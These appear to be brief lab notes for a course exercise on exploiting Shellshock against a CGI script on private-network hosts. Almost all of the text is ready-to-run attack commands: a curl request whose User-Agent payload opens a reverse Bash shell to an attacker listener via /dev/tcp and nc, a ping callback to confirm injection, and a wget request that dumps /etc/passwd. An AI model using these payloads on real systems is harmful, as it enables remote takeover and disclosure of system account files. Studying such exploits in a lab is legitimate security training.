Reverse shell command with curl - `url -v -A "() { test; }; /bin/bash -i > /dev/tcp/192.168.38.131/4444 0<&1 2>&1 "  http://192.168.38.130/cgi-bin/sec335.cgi`, run another terminal thats listening with nc -lnvp 4444

192.168.38.131/4444 = attacker IP and listening port

http://192.168.38.130/cgi-bin/sec335.cgi = target IP

Ping back - `curl -v -A "() { test; }; /bin/ping -c 3 192.168.38.131"  http://192.168.38.130/cgi-bin/sec335.cgi`

wget password folder - `wget -U "() { test;};echo \"Content-type: text/plain\"; echo; echo; /bin/cat /etc/passwd" http://192.168.38.130/cgi-bin/sec335.cgi`
